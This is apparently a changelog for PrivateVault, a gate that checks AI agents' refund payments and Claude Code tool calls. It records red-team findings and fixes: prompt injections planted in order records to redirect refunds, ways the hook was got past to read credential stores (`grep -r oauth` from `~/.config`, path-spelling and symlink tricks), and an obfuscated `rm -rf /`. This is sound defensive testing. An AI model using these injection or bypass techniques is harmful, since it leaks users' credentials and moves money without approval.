- **`PV_RECEIVER_CLOCK_SKEW_SECONDS`** (0..30, default 0) sets the receiver
  gate's tolerance at both ends of a permit's window; outside 0..30 the gate
  does not start. Found by probing with the gate's clock shifted: 45 s behind,
  every fresh permit was refused and refunds stopped.
  `tests/network/test_receiver_hardened.py::test_clock_skew_setting`.
- **Time refusals report the offset** by the receiver's clock and point at
  clock sync, e.g. "it starts in 20.0s by this receiver's clock (tolerance
  5s)". Receipts are unchanged.
  `tests/receiver/test_receiver_gate.py::test_time_refusals_say_how_far_off`.
- The live refund demo tolerates 5 s; bootstrap version 3 regenerates older
  run directories. `tests/demos/test_live_checkout_bootstrap.py` (also pins
  the stale-directory regeneration added with ADR 0043).

### ADR 0043: daily limits per customer are counted on the server
- **`PV_DECIDE_LIMITS`** counts allowed decisions per key (e.g. `customer_id`)
  per calendar day and claims each atomically at decide: over `max_count` is
  a BLOCK; over `max_amount` is a BLOCK unless the ALLOW was a human
  approval. Released if the decision is not sealed. SQLite or shared
  PostgreSQL. `agent_dna/decide_limits.py`, `tests/test_decide_limits.py`,
  `tests/test_pg_ledgers.py::test_decide_limits_hold_across_instances`.
- **Found by probing:** five Rs 19,999 refunds for one customer fired at once
  were all paid (Rs 99,995, limit three). Now three are paid.
  `tests/demos/test_live_checkout_limits.py::test_parallel_smurfing_pays_three`.
- **Live refund demo:** at most 3 refunds and Rs 60,000 per customer per day
  (India time). A new fact, `customer_amount_today_after`, and policy rule,
  `daily-amount-limit`, hold a refund for approval when the day's total
  would pass Rs 60,000. `::test_daily_amount_needs_a_human`.
- **Bootstrap regenerates a stale run directory** (made by an older demo)
  instead of starting services that refuse their settings.
- Not done: counting refunds made outside PrivateVault.
- Documented test count: 3223+.
- **Fixed: concurrent decides for one agent no longer fail with HTTP 500.**
  In single-writer mode the recorder kept each agent's chain head in memory
  with no lock; the server runs requests on a thread pool, so two decides for
  one agent read the same head and the second insert broke the
  `(agent_id, prev_hash)` unique index (fail closed, but an unhandled 500).
  Found by the new smurfing test failing 5 times in 12 on CI's machine.
  `DecisionRecorder` now serializes each agent's read-head, sign, append and
  advance; other agents are not held. Noted, not fixed, since ADR 0041.
  `tests/test_multi_writer_safety.py::test_one_recorder_many_threads_same_agent_single_writer`;
  the concurrency tests for ADRs 0041 to 0043 now require exact results.

### Dashboard audit exception removed
- GHSA-fc5q-39xc-vjpf (`picomatch`) is no longer reported against the
  installed `picomatch` 4.0.7: `npm audit` finds 0 vulnerabilities. The
  audit check failed `ci / dashboard` because the exception no longer matched
  anything, which is what it is for. The exception is removed; the file
  stays, empty, for the next one. The well-formedness test accepts an empty
  list.

### ADR 0042: delegation budgets, argument constraints and depth limits
- **`pv-delegation/2` links** may carry `budget` (cumulative), `constraints`
  (allowed argument values) and `max_depth` (further hops). Each narrows like
  `max_amount`; v1 links are unchanged. `issue_link(..., budget=,
  constraints=, max_depth=)`.
- **Budgets are charged atomically on `/v1/decide`:** every budgeted link of
  a verified chain, all or nothing, in the decision store; released if the
  decision is not sealed. Found by probing: Rs 27,000 allowed from a Rs 10,000
  pool when A and two siblings spent at once; now two of three Rs 4,500
  spends pass. `tests/multi_agent_security/test_delegation_v2.py`,
  `tests/test_pg_ledgers.py::test_delegation_budget_holds_across_instances`.
- **Constraints:** a refund for merchant M-999 under a link limited to M-101
  is refused (`delegation_constraint_violated`). **Depth:** a hop past
  `max_depth` is refused.
- Not done: time-reset budgets, range or pattern constraints, a spend ledger
  on the library's `authorize` path.

### Infrastructure faults around a real model
- `demos/live_checkout/agent.py --fault-race`: request #5's refund call
  reaches two independent workers at the same instant (a redelivered
  message). `--fault-lost-response`: request #3 is paid and its answer is
  lost; the framework retries once automatically; the model is told the
  outcome is unknown and gets another turn. `--all-faults` adds
  `--compromised-tool`; `--no-fallback` keeps every answer the requested
  model's. Each row records every extra delivery and retry, and the end
  screen reads the destination ledger for each faulted order.
- Scripted model, whole queue, every fault: #11 and #15 pay nothing, #5 and
  #3 are paid once. The second worker on #5 is refused at decide
  (`TRANSACTION_RESERVED`, ADR 0041); both retries on #3 are refused by
  `duplicate-refund`. `tests/demos/test_live_checkout_faults.py`.
- Not yet run with a live model.

### Documented test count: 3177+
- `rust / rust-conformance` failed on `master` at #246:
  `tests/test_claim_counts.py` found README.md, WHAT-WE-DO-NOT-CLAIM.md and
  `examples/composed_line_demo.py` claiming 3139 tests against 3185
  collected, past the 40-test tolerance. That job installs dependencies
  unpinned and collects 8 more tests than the locked environment (3177),
  so it crossed the line first. The claim is now 3177+, which neither
  environment falls below.

### Prompt ablation: six harder attacks
- `--attacks hard` (or `all`): six attacks on real orders. Two plant an
  instruction in a free-text `notes` field of the order record the model
  reads (redirect the refund to a finance account; pay 10x as goodwill), one
  claims there in the record that the earlier refund was reversed; the
  others carry a fake policy update in the customer's message, a forged
  order record pasted by the customer, and a claimed approval ID with
  urgency. The note reaches only the model; the judge and PrivateVault use
  the true record. Requests whose right answer is to refund as asked are
  scored as controls.
- A stand-in model that follows planted notes proposes six unsafe refunds;
  through the real money path PrivateVault blocks all six by the matching
  rule (payee-mismatch, refund-exceeds-original, duplicate-refund), Rs 0
  paid. `tests/demos/test_live_checkout_ablation.py::test_credulous_model_through_privatevault`.
- The report shows fallback as n/a for the obedient stand-in. Not run yet
  against a live model.

### Prompt ablation: make the model wrong, then measure PrivateVault
- The live run (claude-fable-5-2, 233 single-model trials of 240) produced
  no unsafe proposal under any of 15 variants, including the deliberately
  bad probes: the model, not the prompt, refused the six attacks, so the run
  said nothing about PrivateVault.
- `--model obedient`: a built-in stand-in, no API and no cost, that refunds
  exactly what the customer asks. `--through-gate`: every proposed refund
  goes through the real money path (decide, approval, permit, receiver gate,
  mock payments API) on fresh services, and the report gives, per proposal,
  PrivateVault's decision, the rule, the approval, the gate's answer and the
  destination ledger. Runs that cannot reach the gate are reported, never
  counted as stopped.
- Obedient model, all eight requests: six unsafe proposals, six blocked at
  decide by the matching rule (refund-exceeds-original, payee-mismatch,
  duplicate-refund, velocity-limit, hard-cap, payee-mismatch), Rs 0 paid;
  both honest refunds paid.
  `tests/demos/test_live_checkout_ablation.py::test_obedient_proposals_through_privatevault`.
- Not shown: harder attacks (instructions in the order record or in what an
  approver reads), and rates: one deterministic stand-in, not a sample.

### A red claim gate shows its tracebacks
- `tools/prove.py` captured pytest's output and printed one line per failed
  test, so CI logs never held a traceback. An intermittent failure on
  `master` (`tests/multi_instance/test_two_processes.py::test_database_outage_fails_closed_and_recovers`,
  `httpx.ReadError: Connection reset by peer`, ci #848; the same commit
  passed in ci #847 and 8 local runs) could not be diagnosed.
- On a red run it now prints pytest's FAILURES and ERRORS sections to the log
  (last 40,000 characters). The sealed report's fields are unchanged.
  `tests/test_prove_manifest.py::test_failure_details_are_printed_for_the_log`,
  `::test_red_run_prints_tracebacks_and_keeps_the_report_shape`.
- The intermittent failure itself is not fixed: whether the API dropped a
  request during the outage or the test reused a broken connection during
  recovery is what the next failing log will show.

### Prompt ablation: run one model only
- First live run (claude-fable-5-2, 240 trials, 15 variants): no unsafe
  proposal under any variant. Server-side fallback answered 7 trials, all on
  request #14, with another model (claude-opus-4-8), including both refunds
  issued on #14 with policy rule 2 removed; those cells measured that model.
- `--no-fallback` sends no fallback parameters (`AnthropicLLM(fallback=False)`),
  so every answer is the requested model's and a request it will not serve
  is recorded as refused. The report states whether fallback was on, marks
  cells with refusals, errors and other-model answers, and lists each such
  trial. The live demo's default is unchanged (fallback on).
  `tests/demos/test_live_checkout_ablation.py::test_no_fallback_sends_no_fallback_parameters`,
  `::test_refusal_is_listed_not_judged`.

### Dashboard audit gate: named, dated exceptions
- A high-severity advisory (GHSA-fc5q-39xc-vjpf, ReDoS in `picomatch`) is
  reported against every published `picomatch` version. It reaches the
  dashboard only through `vite`, a build-time dependency; it is not in the
  built bundle, and the runtime audit (`--omit=dev`) is clean. The only
  automated fix downgrades `vite` 8 to 6. It failed `ci / dashboard` on every
  pull request.
- `npm audit --audit-level=high` in CI is replaced by `npm run audit:check`
  (`dashboard/scripts/audit-check.cjs`): any high or critical advisory fails
  unless `dashboard/audit-exceptions.json` names it with a reason and an
  expiry date. An expired exception fails, and so does one that no longer
  matches a reported advisory. This one expires 2026-12-18.
  `dashboard/tests/audit-check.test.cjs`.

### Prompt ablation harness for the live refund demo
- **`uv run python -m demos.live_checkout.ablation`** runs the demo's prompt
  stack against its refund requests with one component removed, or one
  probe sentence added, per variant (15 variants) and counts the refunds the
  model proposes that the policy forbids, judged from the order record. It
  needs `ANTHROPIC_API_KEY` and `--extra live`; `--max-usd` stops the run, a
  model without a known price needs `--price`, and every trial records the
  model that answered. `tests/demos/test_live_checkout_ablation.py` runs it
  with a fake model.
- Not run in CI and not yet run against a live model.

### A sent, unconfirmed request is reported as outcome unknown
- Found while testing a lost response: when the request was delivered, the
  gate admitted it and the upstream paid, but the answer never came back
  (a timeout), the sidecar correctly returned `INDETERMINATE`. The live
  refund demo then recorded the row as **prevented ("tampered")**, counted
  the amount in "PrivateVault prevented", and told the model **"Nothing was
  paid"**. The money had moved. The treasury demo did the same; the agent
  runner returned no error.
- Both demos now record the row as outcome unknown: not paid, not
  prevented, excluded from the prevented headline, shown as
  `UNKNOWN: reconcile` with a warning line in the banner. The model is told
  the refund may have been paid and must not be issued again. The runner
  sets `error`. Saved runs from before this change still load.
- `demos/live_checkout/attacks.py::response_lost_after_payment`,
  `tests/demos/test_live_checkout_attacks.py::test_unknown_outcome_is_not_counted_as_prevented`.
- Not done: resolving an unknown outcome. Nothing yet reads the receiver's
  receipts to settle it; that is the reconciliation step.

### A delivered, refused request is not recorded as done
- Found by the attack corpus: the sidecar's outcome is `EXECUTED` whenever
  the bytes are delivered, including when the receiver gate answers 409. The
  live refund demo recorded such a row as paid and told the model "Refund
  paid"; the treasury demo and `agents/core/runner.py` made the same
  assumption. No money moved.
- `agents/core/transport.py` records the receiver's status and
  `receiver_refusal()` reads it. The two demos record the row as refused with
  the receiver's status and reason; the runner sets `error` and
  `receiver_status` and returns no result.
  `tests/demos/test_live_checkout_attacks.py::test_delivered_and_refused_is_not_recorded_as_paid`,
  `::test_receiver_refusal_reads_the_receivers_answer`.
- Not changed: the dispatcher's outcome, witness and closure record.

### Money-path attack corpus for the live refund demo
- **`uv run python -m demos.live_checkout.attacks`** attacks the path the
  money takes on the demo's own services: changed amount, replay, concurrent
  presentation, repeated mint, approval reuse, and a refund decided twice
  with and without the server's reservation. It checks the destination
  ledger after each attack and reconciles it with the signed receipts.
  `tests/demos/test_live_checkout_attacks.py`.
- It reports a direct post to the mock upstream as NOT PREVENTED (found by
  reconciliation, not stopped).
- Found, not fixed: the sidecar's `EXECUTED` outcome is returned when the
  receiver refused the request with 409; the demo's table would count that
  row as paid. No money moves. Documented in WHAT-WE-DO-NOT-CLAIM.md.
- Not done: property-based fuzzing (no `hypothesis` in the locked
  dependencies) and anything against a real payment provider.

### ADR 0041: the server reserves a business transaction at decide
- **`PV_DECIDE_TRANSACTION_KEYS`** maps a sealed write operation to a field
  of the sealed action parameters. The first mintable ALLOW reserves that
  transaction; a second is sealed as a BLOCK (`TRANSACTION_RESERVED`) naming
  the holding decision until the first decision can no longer mint
  (decision window plus five seconds). A declared key that the action does
  not carry is a BLOCK (`TRANSACTION_KEY_MISSING`). Opt-in; unset, decide is
  unchanged. `agent_dna/decide_reservation.py`,
  `tests/test_decide_reservation.py`.
- Reservations live with the decision store, on SQLite or the shared
  PostgreSQL database: twenty concurrent claims from two replicas grant one.
  `tests/test_pg_ledgers.py::test_reservation_has_one_holder_across_instances`.
- The live refund demo sets it: the second decide for a refund is blocked at
  the server, and with it removed the receiver still pays once (ADR 0040).
  `tests/demos/test_live_checkout.py::test_second_decide_for_one_refund_is_blocked`,
  `::test_two_decisions_for_one_refund_pay_once`.
- Not done: early release, a required key, deriving the key from the system
  of record. Noted, not fixed: concurrent decides for one agent on SQLite
  can fail to seal a record (fails closed; predates this change).

### ADR 0040: a receiver names its business key, or says it has none
- **The receiver kit refuses to start without `PV_RECEIVER_TRANSACTION_KEYS`**
  unless `PV_RECEIVER_ALLOW_NO_TRANSACTION_KEY=1`; a key plus the flag is a
  contradiction, and an empty mapping is not a key. The start-up summary names
  the relaxation. `tests/network/test_receiver_hardened.py::test_transaction_key_is_required`,
  `::test_transaction_key_settings_are_checked`. **Breaking for kit
  deployments that set no key:** declare one or set the flag.
- **Found by audit at `03cd1f6`:** the live refund demo paid one refund twice
  when two decisions were taken before the first was paid. The demo gate now
  declares `refund_id` and pays once; the second permit gets 409
  `RECEIVER_DUPLICATE_TRANSACTION`.
  `tests/demos/test_live_checkout.py::test_two_decisions_for_one_refund_pay_once`.
- With the key declared, the demo's replay row is refused as
  `RECEIVER_DUPLICATE_TRANSACTION` instead of `RECEIVER_PERMIT_CONSUMED`
  (both 409, nothing paid); the table's gate column is six characters wider.
- The treasury demo and the kit's compose file set the flag explicitly;
  behaviour unchanged. Not done here: decide-time reservation, and deriving
  the key from the system of record.

### ADR 0039 built: a decision and an approval execute at most once
- **The receiver claims the decision and the approval each permit was
  minted from**, in its own ledger (`receiver_sources`), and refuses a
  second, different permit for either with 409
  `RECEIVER_DUPLICATE_DECISION` or `RECEIVER_DUPLICATE_APPROVAL`, with or
  without a business key. Both digests were already signed fields of every
  permit; no permit format changed (the proposal said otherwise, wrongly).
  `tests/receiver/test_receiver_sources.py`.
- **N-1 reproduced end to end:** the agent-side rows are deleted, the real
  server mints a second signed permit, and the receiver refuses it.
  `tests/multi_agent_security/test_double_mint_at_the_receiver.py`. The
  second mint itself still happens; condition 3 stays.
- Receiver test permits now each carry their own decision and approval, as
  a real runtime's do.

### Review of #232 and the open leftovers
- **A glued option is judged by where it really points** (N-11):
  `env -C/tmp/proj/link` resolves the link like the spaced form; relative
  glued values (`env -Clink`, `tar -xzClink`) are judged per program.
- **A link-following recursive read walks the tree first**: `grep -R`,
  `find -L`, `rg --follow`, `cp -L`, `rsync -L`, `tar -h`, `zip -r`,
  `scp -r`. A link to a credential store, secret file or home directory
  asks; so does a tree over 50,000 entries.
  `tests/test_redteam_claude_code.py`.

### Review of #230/#231
- **A glued working-directory option is judged** (N-9): `env -C/path` and
  `sudo -D/path` were allowed where `env -C /path` asked.
- **A symlinked working directory is judged by its real path**: with the
  session in a symlink to `~/.config`, `grep -r oauth` (with or without
  `.`) printed the token. The hook now sends the real path, and the runtime
  also checks the real path where it exists.
  `tests/test_redteam_claude_code.py`.
- **ADR 0039 corrected**: the revocation table is `grant_revocations`, not
  `suspensions`; it no longer says conditions 3 and 4 merge, and lists the
  cases where both permits still execute (no business key, two receiver
  ledgers, a restored receiver ledger, a receiver not upgraded).
- Plugin README describes the no-path recursive read rule as it now is.

### Review of #228/#229
- **A bare recursive read from inside a credential store is caught** (N-8):
  `grep -r oauth` with no path, run while the session is in `~/.config`,
  `~/.config/gh`, `~/.ssh` or `~/.aws`. `tests/test_redteam_claude_code.py`.
- **ADR 0039 (proposed): single use for payments is enforced where the money
  moves.** For N-1 (database writers deleting single-use rows): no change
  inside the database can stop that, so the receiver kit's own ledger, with
  a business transaction key per payment operation, is proposed as the
  control of record. It records what that covers today, the alternatives
  and their cost, and what stays open. No enforcement code changed for N-1.

### Review of #228
- **An empty `--public-key` no longer falls back to the embedded key.**
  `--public-key ""`, or an unset shell variable, was treated as no key, so a
  forged backup still verified and restored. An empty key is now an error.
- **The restore cut-off is inclusive and rounded up**, so a decision sealed
  in the same second as the restore does not mint.
- **`PV_MINT_NOT_BEFORE` set to something that is not a finite number**
  (empty, `nan`) refused nothing; it now refuses every mint.
- **`--trust-embedded-key` reports `origin_verified: false`** with a warning,
  on verify and on restore.
- **The dump a manifest names must be inside the backup folder.** `../`,
  absolute paths and symlinks leading out are refused.
  `tests/test_backup.py`, `tests/multi_agent_security/test_mint.py`.

### Review of #227
- **Backups need a pinned key.** `verify` and `restore` without
  `--public-key` checked the manifest against the key inside it, which a
  forged backup passes. They now refuse; `--trust-embedded-key` is the
  explicit way to check for corruption only.
- **Restore says what it cannot restore**, and prints a
  `PV_MINT_NOT_BEFORE` value. With it set, no decision sealed before the
  restore mints.
- **`/v1/verify` re-reads the store.** An in-place edit that kept the old
  hash was reported intact until a restart. The response also states what
  it does not verify.
- **A revoked agent is refused with or without a chain.**
- **Three more reads of credential stores are caught:** climbing out of one
  home directory into another (`~/../user`), a recursive reader given no
  path while run from a home directory or `/`, and `.s*`/`.a*` globs typed
  in a home directory. Not caught: a recursive read following a symlink
  inside the project.
- **Open, documented, not fixed:** the single-use, consumed-approval and
  revocation tables are not protected from someone who can write to the
  database, with or without signing. `docs/MULTI-AGENT-SECURITY.md` records
  the reviewer's seven conditions for payment use, and no longer suggests
  that signing makes database write access safe.

### Review of #226
- **Minting re-checks the stored decision.** It trusted the record as read
  from the database: an edited seal expiry, a grafted seal and a stored
  BLOCK flipped to ALLOW each minted a signed permit. The record's hash is
  now recomputed on every mint and, with decision signing on, its stored
  signature is verified against the trusted keys. With signing off only the
  hash is checked; that limit is pinned by a test and documented.
  `tests/multi_agent_security/test_mint.py`.
- **A respelled capability no longer walks past `required_for`.**
  `CRM.read_contact` did not match `crm.`, was allowed with no seal and
  minted. The requirement is matched after folding, and non-ASCII names
  always need a chain while `required_for` is in use.
- **A decision with no chain follows the delegation file at mint**, and is
  refused while the file does not load.
- **More reads from above the home directory are caught** (not all: see the
  entry above for what a later review still got through): recursive readers
  pointed at `/`, `/home`, `/Users` or `~/..`, globs that can expand to
  `.config`, and the Read, Grep and Glob tools pointed at or above home.
  `tests/test_redteam_claude_code.py`.
- Documentation corrected in the three places it overclaimed, and the
  reviewer's conditions for payment use are recorded in
  `docs/MULTI-AGENT-SECURITY.md`.

### Review of #225
- **High: an approved hold now carries the delegation seal.** The seal was
  added only when the engine allowed outright. A delegated action that was
  held and then approved produced an ALLOW with no seal, so minting checked
  neither the chain's expiry nor its revocation. The seal is now appended
  to every ALLOW after any approval is applied, and minting refuses a
  decision that requires a chain and carries no seal.
  `tests/multi_agent_security/test_mint.py::test_approved_allow_does_not_mint_after_its_chain_expired`.
- **Revocation routes.** The seal records the key each party verified
  under; minting refuses if a party's key was rotated or the party removed.
  `PV_DELEGATION_FILE` is re-read when it changes, so a revocation applies
  without a restart, and an unloadable edit refuses everything.
- **Names in `revoked_agents` and `required_agents` must match a pinned
  identity exactly**; a stray space or different capitalization refused to
  load nothing and revoked no one. Consensus voter names get the whitespace
  rule. Duplicate keys in either configuration file refuse to load.
- **Three more spellings of the token stores are caught:** `~user/.config`,
  `.config` typed in the home directory (the hook now sends the working
  directory), and a recursive reader pointed at the whole home directory.
  `tests/test_redteam_claude_code.py`.
- **IPv6 forms of the metadata address** (IPv4-compatible, NAT64, 6to4) are
  classed as metadata and blocked.
- Documentation corrected where it overclaimed: revocation is per server
  from its own file, the `~/.config` rule covers named forms only, and the
  name rule's scope is stated.

### Reviews of #223 and #224
- **High: an expired delegation no longer mints.** A sealed ALLOW could be
  taken to `/v1/authorize` after its delegation chain had expired and a
  permit was issued. An allowed decision now seals the chain's expiry, links
  and identities; minting refuses after the expiry, caps the permit at it,
  and refuses if anyone in the chain has since been revoked.
  `tests/multi_agent_security/test_mint.py`.
- **Token-store rules survive path spelling.** `~/.config//gh`, `/./`,
  `..`, globs such as `g?` and `g[h]`, and a recursive read of `~/.config`
  each read the GitHub or gcloud token with no prompt. Paths are folded
  before the two-component rules are applied, globs under `.config` are
  judged against the store names, and the whole `~/.config` directory counts
  as sensitive. `tests/test_redteam_claude_code.py`.
- **Unresolved host names are classed `private` by the hook itself.** The
  earlier fix added an `unresolved` class that only a new `policy.json`
  held, and `pv up` never overwrites that file, so existing installs were
  unaffected. Every shipped policy already requires a person for `private`.
  `host_resolved: false` is sent alongside.
- **The proof covers the dispatch adapter and serialization**, and
  `execution_action.parameters` must equal `arguments` as JSON values: `1`
  no longer matches `true` or `1.0`.
- Identity names with surrounding whitespace or non-printable characters
  refuse to load.

### Review of #223: delegation gate and two older gaps
- **A presentation now covers where the action runs.** It was signed over
  the agent, capability and arguments only, so with a valid proof the
  target resource, the principal acted as and the destination could each
  be changed and still allow. The signed value now includes the dispatch
  the runtime seals (`sealed_dispatch`), the same values `/v1/decide`
  exposes as `evidence.bound`.
  `tests/multi_agent_security/test_gate.py::test_server_refuses_a_valid_proof_moved_to_another_target`.
  **Breaking for anything already signing presentations:** pass the sealed
  dispatch to `delegated_action_id`.
- **A delegation refusal is a BLOCK (403), no longer a hold (202).** The
  Claude Code hook showed the hold as a prompt the user could allow.
- **A read-only ledger file now refuses startup and fails `/ready`.** The
  probe only took the write lock, which succeeds on a read-only database
  file in WAL mode; it now writes and rolls back. `/ready` also probes the
  delegation gate's ledger, and a ledger failure inside the gate is a named
  refusal. `tests/multi_agent_security/test_hardening.py`.
- **Claude Code hook: a name that does not resolve is `unresolved`, not
  `public`**, and the shipped policy requires a person for it. A resolver
  stalling past the timeout made any name public.
- **gcloud, GitHub CLI and Azure CLI token files are credentials** for the
  hook, the shell guard and the sandbox settings.
  `tests/test_redteam_claude_code.py`.
- At that point, not fixed: a decision allowed before an identity is revoked
  could still mint. Fixed in the entry above.

### Multi-agent security: delegation on the decision path, and the findings left open
Scope and limits: `docs/MULTI-AGENT-SECURITY.md`.

- **Delegation is enforced inside `/v1/decide`.** `PV_DELEGATION_FILE` pins
  roots, agent keys, an audience and where a chain is mandatory. The gate
  only restricts; the holder proves its key with a signed presentation bound
  to the chain, the exact action and the deployment, spent once in the
  shared ledger; a refusal cannot be approved; an allowed decision seals the
  chain hash in its reason. `tests/multi_agent_security/test_gate.py`.
- **Single-use ledger in PostgreSQL**, used automatically with
  `PV_DATABASE_URL`, so replicas on separate hosts share it.
- **Clock skew:** a used vote is kept 300 seconds past its expiry, so a
  replica with a fast clock cannot free it.
- **Ledger health:** an unwritable or corrupt ledger refuses startup; a
  later failure is a named hold and turns `/ready` to 503.
- **Voter labels are normalized** and non-ASCII labels refused, so spelling
  variants and look-alikes cannot satisfy an independence rule.
- **One key is one identity:** a key pinned under two names, or as root and
  agent, is refused. `revoked_agents` revokes an identity, which a link-hash
  revocation alone does not.
  `tests/multi_agent_security/test_hardening.py`.

### Multi-agent security review follow-up

- Counterparty audits recompute DRP record hashes before checking held
  checkpoints. Editing payloads while retaining their old hashes now fails.
  Receipts use the validated stored count; acknowledgement verification
  recomputes the checkpoint hash and binds that count. Corrupt checkpoint
  files and malformed exports return audit failures. Regressions and
  standalone-verifier parity: `tests/multi_agent_security/test_counterparty.py`.
- Delegation refuses oversized/non-finite numbers rather than throwing
  before signature verification. **Breaking:** `authorize` now requires
  proof of the final delegate's pinned key on a receiver-issued, single-use
  challenge covering the exact request hash. The challenge state is local
  to the receiving instance; there is no bearer fallback or integration
  into `/v1/decide`. Migration and remaining review findings are documented
  in `docs/MULTI-AGENT-SECURITY.md`. Regressions include copied chains,
  changed requests, wrong keys, expiry and 16 concurrent attempts at one
  proof: `tests/multi_agent_security/test_delegation.py`.
- The multi-agent demo now uses real DRP records and exercised 11 scenarios at that point,
  including copied-chain refusal, proof replay and payload-only tampering.
- Concurrent quorum-ledger startup retries `SQLITE_BUSY` while enabling WAL,
  with a ten-second bound and connection cleanup on failure. Consumption is
  not retried. The race test now propagates worker failures instead of
  waiting forever at its barrier. `tests/multi_agent_security/test_quorum_hardening.py`.

### Multi-Agent Security Layer (`agent_dna/multi_agent_security/`)
Owner: Chandan Galani. Scope and limits: `docs/MULTI-AGENT-SECURITY.md`.

- **Delegation that can only shrink (`pv-delegation/1`).** Signed chains in
  which each link narrows the one before it (capabilities, per-action
  ceiling, expiry, onward delegation), verified offline against
  operator-pinned keys. Library only: not consulted by `/v1/decide`.
  `tests/multi_agent_security/test_delegation.py`.
- **Voter independence.** `require_distinct` in `PV_CONSENSUS_FILE` requires
  approving voters to span distinct declared models, providers or operators.
  Enforced on the live path.
- **Single-use quorums across replicas.** `PV_CONSENSUS_NONCE_DB` names a
  SQLite ledger shared by every replica, so a cleared quorum cannot be
  replayed to another replica or after a restart. Closes the per-process
  limit noted under F-3 for replicas that share a volume.
  `tests/multi_agent_security/test_quorum_hardening.py`.
- **Mutual checkpoints.** `CounterpartyLedger` keeps the other party's
  signed checkpoints, issues signed receipts, and audits later exports
  against them. `tests/multi_agent_security/test_counterparty.py`.
- `examples/multi_agent_security_demo.py` attempts each attack and exits
  non-zero if one succeeds.

### Three high-severity findings from the 2026-11-10 adversarial review
Full write-up: `docs/findings/ADVERSARIAL-REVIEW-2026-11-10.md`.

- **A policy hold no longer hides the levels below it (F-1).** A
  customer-policy `require_approval` rule returned first, so consensus,
  authorization, economics and drift never ran, and because a policy hold is
  approvable an approval then allowed actions those levels would have held
  or, under the secure profile, blocked. A policy hold is now additive: the
  lower levels run, the stricter verdict stands, an approval lifts the hold
  only if every level that fired is approvable, and the secure profile's
  ungranted BLOCK applies whichever level fired first. The other level is
  sealed into the record's reason (`also held by ...`). A policy `block` and
  the existing approval flow (ADR 0020) are unchanged.
  `tests/test_policy_hold_is_additive.py`, including the property that adding
  a rule never makes a verdict more permissive over all 16 combinations of
  the lower levels.
- **Signed checkpoints make record deletion detectable (F-2).** Removing the
  end of an agent's chain, a whole agent, or one execution event passed
  `verify_records.py` in signed mode. New `GET /v1/audit/checkpoint` and
  `python -m agent_dna.checkpoint` produce a signed `pv-checkpoint/1`
  commitment to the whole log; `verify_records.py --checkpoint` fails an
  export that does not extend it. The verifier now prints whether origin and
  completeness were verified (F-7), rejects numbers that overflow to infinity
  (F-8), and reports a non-object line instead of raising (F-9).
  `tests/test_checkpoint_completeness.py`,
  `tests/test_api_completeness_and_quorum.py`.
  **`tools/verify_records.py` changed: sync the copy in `drp-spec`; the pin
  in `tests/test_verifier_spec_parity.py` is updated here.**
- **Consensus rules are the operator's, not the submitter's (F-3, F-4).**
  The threshold, trust weights and action id used to arrive with the votes.
  `PV_CONSENSUS_FILE` now pins the voter roster, weights, Ed25519 public keys,
  threshold and `required_for` capabilities
  (`examples/config/consensus.example.json`); votes are `pv-vote/2`, signed
  with the voter's own key for the exact agent, capability and arguments
  under decision; a cleared quorum is single-use per process. Without a
  roster, supplied votes are held. The legacy `pv-vote/1` payload is now a
  JSON array, so a signed REJECT can no longer be re-read as an APPROVE on
  another action. `tests/test_consensus_checker.py`,
  `tests/test_secure_quorum.py::test_vote_payload_has_one_reading`.
  **Breaking for callers that send `threshold` or `trust_scores` in
  `evidence.consensus`: those requests are now held.**
- CI portability from the same review: mypy ignore on the GCP KMS import,
  an explicit validation access in the receiver kit, a root-safe permission
  test, and the README line pins in `tests/test_pilot_isolation.py`.

### The pin is required, and a decision binds the whole input (ADR 0038)
- From an external review: with no decision key pinned the hook now refuses
  every call (`PV_ALLOW_UNSIGNED=1` restores the old behaviour, not for
  production).
- Every call carries `input_sha256`, the digest of the whole tool input, so
  a signed allow for one file content does not cover another. MCP inputs are
  sent whole; over 256 KiB they are refused instead of truncated.
- Plugin 0.7.0. `tests/test_signed_decisions.py`.

### An approval needs a person to see it (ADR 0037)
- Found live: in Claude Code's auto mode, a Read of `.env` that the policy
  sends for approval ran with no prompt. The hook now turns "ask" into
  "deny" unless Claude Code is in a mode that shows it to a person (default,
  plan), and says how to approve it. Plugin 0.6.1.
- `tests/test_signed_decisions.py::test_an_ask_no_one_would_see_is_refused`.

### `pv approve`: a person approves one wrapped payment call (ADR 0036)
- `pv approvers init --principal <you>` creates a local approver bundle that
  `pv wrap` pins. A call the policy sends for approval is refused with an id;
  `pv approve <id>` (terminal and typed `yes` required) signs a five-minute,
  single-use approval for that exact action; the retry runs once.
- The connector carries an approval to the engine with the action's digest,
  so ADR 0020's checks apply; a replayed or re-filed approval is refused.
- `tests/test_pv_approve.py` (a real server process behind the real command).

### Retest (f6bab6f) follow-ups
- Sandbox: `.env` rules are written as absolute project paths. Claude Code
  resolves relative globs from the settings file's folder, so `**/.env` left
  the project's `.env` readable under `pv claude`; checked live, and a project
  setting cannot switch the sandbox off or re-open the files.
- Hook: a name resolving into 198.18.0.0/15 (fake-IP proxy DNS) is classed
  public; a URL written with such an address stays private. Plugin 0.5.1.
- Tests no longer depend on the machine's DNS resolver.

### Signed decisions (ADR 0035)
- `pv up` creates an owner-only Ed25519 signing key, signs every decision
  and publishes `decision-key.pub`; `/v1/decide` returns the signature.
- The hook accepts an allow or ask only when the record is signed by the
  pinned key (`PV_DECISION_KEY` or `PV_HOME/decision-key.pub`) and names this
  agent, capability, request and arguments, within ten minutes. Forged,
  replayed, re-labelled or foreign-key answers are refused. Ed25519 is
  verified in the standard library (`hooks/pv_ed25519.py`), checked against
  libsodium. Plugin 0.5.0. `tests/test_signed_decisions.py`.

### `pv claude`: Bash in the OS sandbox (ADR 0034)
- `pv up` writes `~/.privatevault/claude-settings.json`; `pv claude` starts
  Claude Code with it. Every Bash command runs in Claude Code's sandbox,
  which must be available and cannot be bypassed by the model, and which
  denies reading PrivateVault's state and credential files (`.env`, `~/.ssh`,
  `~/.aws`, ...) and writing the state, in the kernel.
- `tests/test_claude_sandbox_settings.py`.

### Hook resolves DNS; reading configuration asks
- `net.fetch` host names are resolved (2 s limit) and classed by the worst
  address returned, so a public name for the cloud metadata address is
  blocked. Rebinding between the check and the fetch remains a stated limit.
- Starter policy asks before reading `.mcp.json`, `.claude/` and `.git/`
  contents. Plugin 0.4.2.

### Red team retest (0e262f7): F5 residuals closed
- Shell guard rewrites bash ANSI-C quoting (`$'...'`, `$"..."`) before
  parsing and evaluates `${NAME:-word}`-style defaults and `#`/`%` trims, so
  `cat $'.env'`, `f=${UNDEF:-.env}; cat "$f"` ask and `$'\x72m' -rf /` is
  destructive even under an empty policy.
- `~/.privatevault` is protected whatever `PV_HOME` says.
